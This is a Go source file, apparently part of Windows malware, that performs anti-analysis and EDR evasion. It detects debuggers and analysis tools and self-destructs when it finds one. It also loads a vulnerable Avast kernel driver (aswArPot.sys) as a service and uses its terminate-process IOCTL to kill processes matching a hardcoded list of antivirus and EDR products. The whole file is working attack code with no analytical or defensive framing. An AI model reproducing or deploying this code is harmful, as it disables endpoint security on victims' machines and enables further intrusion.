//go:build windows

package main

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"unicode/utf16"
	"unsafe"

	"golang.org/x/sys/windows"
)

var edrList = []string{
	"avast", "avg", "avira", "bitdefender", "carbonblack", "crowdstrike",
	"cybereason", "cylance", "defender", "elastic", "endgame", "f-secure",
	"fireeye", "kaspersky", "malwarebytes", "mcafee", "msmpeng", "nissrv",
	"palo alto", "sentinel", "sophos", "symantec", "sysmon", "tanium",
	"trend micro", "windows defender", "xagt", "mssense",
}

const (
	serviceName           = "aswArPot.sys"
	ioctlTerminateProcess = 0x9988c094
)

func windowsAntiDebugCheck() {
	ntdll := windows.NewLazySystemDLL("ntdll.dll")
	proc := ntdll.NewProc("NtQueryInformationProcess")
	if proc.Find() == nil {
		var debugPort uintptr
		status, _, _ := proc.Call(
			uintptr(windows.CurrentProcess()),
			7,
			uintptr(unsafe.Pointer(&debugPort)),
			unsafe.Sizeof(debugPort),
			0,
		)
		if status == 0 && debugPort != 0 {
			fmt.Println("[Anti-Debug] Debug port present")
			selfDestruct()
		}
	}

	if isProcessRunningWin("x64dbg") || isProcessRunningWin("ida") || isProcessRunningWin("ollydbg") {
		fmt.Println("[Anti-Debug] Analysis tool")
		selfDestruct()
	}

	_ = terminateEDRProcesses()
}

func isProcessRunningWin(name string) bool {
	snap, err := windows.CreateToolhelp32Snapshot(windows.TH32CS_SNAPPROCESS, 0)
	if err != nil {
		return false
	}
	defer windows.CloseHandle(snap)
	var pe windows.ProcessEntry32
	pe.Size = uint32(unsafe.Sizeof(pe))
	nameLower := strings.ToLower(name)
	if err := windows.Process32First(snap, &pe); err != nil {
		return false
	}
	for {
		exe := utf16ToString(pe.ExeFile[:])
		if strings.Contains(strings.ToLower(exe), nameLower) {
			return true
		}
		if err := windows.Process32Next(snap, &pe); err != nil {
			break
		}
	}
	return false
}

func terminateEDRProcesses() error {
	driverPath := ""
	_ = filepath.Walk(".", func(p string, info os.FileInfo, err error) error {
		if err != nil {
			return err
		}
		if strings.ToLower(info.Name()) == "aswarpot.bin" {
			driverPath, _ = filepath.Abs(p)
			return filepath.SkipDir
		}
		return nil
	})
	if driverPath == "" {
		return fmt.Errorf("driver not found")
	}
	if err := loadDriver(driverPath); err != nil {
		return err
	}
	h, err := windows.CreateFile(
		windows.StringToUTF16Ptr(`\\.\aswSP_Avar`),
		windows.GENERIC_READ|windows.GENERIC_WRITE,
		0, nil, windows.OPEN_EXISTING, windows.FILE_ATTRIBUTE_NORMAL, 0,
	)
	if err != nil {
		return err
	}
	defer windows.CloseHandle(h)

	snap, err := windows.CreateToolhelp32Snapshot(windows.TH32CS_SNAPPROCESS, 0)
	if err != nil {
		return err
	}
	defer windows.CloseHandle(snap)
	var pe windows.ProcessEntry32
	pe.Size = uint32(unsafe.Sizeof(pe))
	if err := windows.Process32First(snap, &pe); err == nil {
		for {
			exe := strings.ToLower(utf16ToString(pe.ExeFile[:]))
			if isInEDRList(exe) {
				var ret uint32
				_ = windows.DeviceIoControl(h, ioctlTerminateProcess,
					(*byte)(unsafe.Pointer(&pe.ProcessID)), 4, nil, 0, &ret, nil)
			}
			if err := windows.Process32Next(snap, &pe); err != nil {
				break
			}
		}
	}
	return nil
}

func loadDriver(path string) error {
	scm, err := windows.OpenSCManager(nil, nil, windows.SC_MANAGER_ALL_ACCESS)
	if err != nil {
		return err
	}
	defer windows.CloseServiceHandle(scm)
	svc, err := windows.OpenService(scm, windows.StringToUTF16Ptr(serviceName), windows.SERVICE_ALL_ACCESS)
	if err == nil {
		var st windows.SERVICE_STATUS
		_ = windows.QueryServiceStatus(svc, &st)
		if st.CurrentState == windows.SERVICE_STOPPED {
			_ = windows.StartService(svc, nil)
		}
		windows.CloseServiceHandle(svc)
		return nil
	}
	svc, err = windows.CreateService(
		scm, windows.StringToUTF16Ptr(serviceName), windows.StringToUTF16Ptr(serviceName),
		windows.SERVICE_ALL_ACCESS, windows.SERVICE_KERNEL_DRIVER, windows.SERVICE_DEMAND_START,
		windows.SERVICE_ERROR_IGNORE, windows.StringToUTF16Ptr(path),
		nil, nil, nil, nil, nil,
	)
	if err != nil {
		return err
	}
	defer windows.CloseServiceHandle(svc)
	return windows.StartService(svc, nil)
}

func isInEDRList(name string) bool {
	for _, e := range edrList {
		if strings.Contains(name, e) {
			return true
		}
	}
	return false
}

func utf16ToString(c []uint16) string {
	var s []uint16
	for _, v := range c {
		if v == 0 {
			break
		}
		s = append(s, v)
	}
	return string(utf16.Decode(s))
}
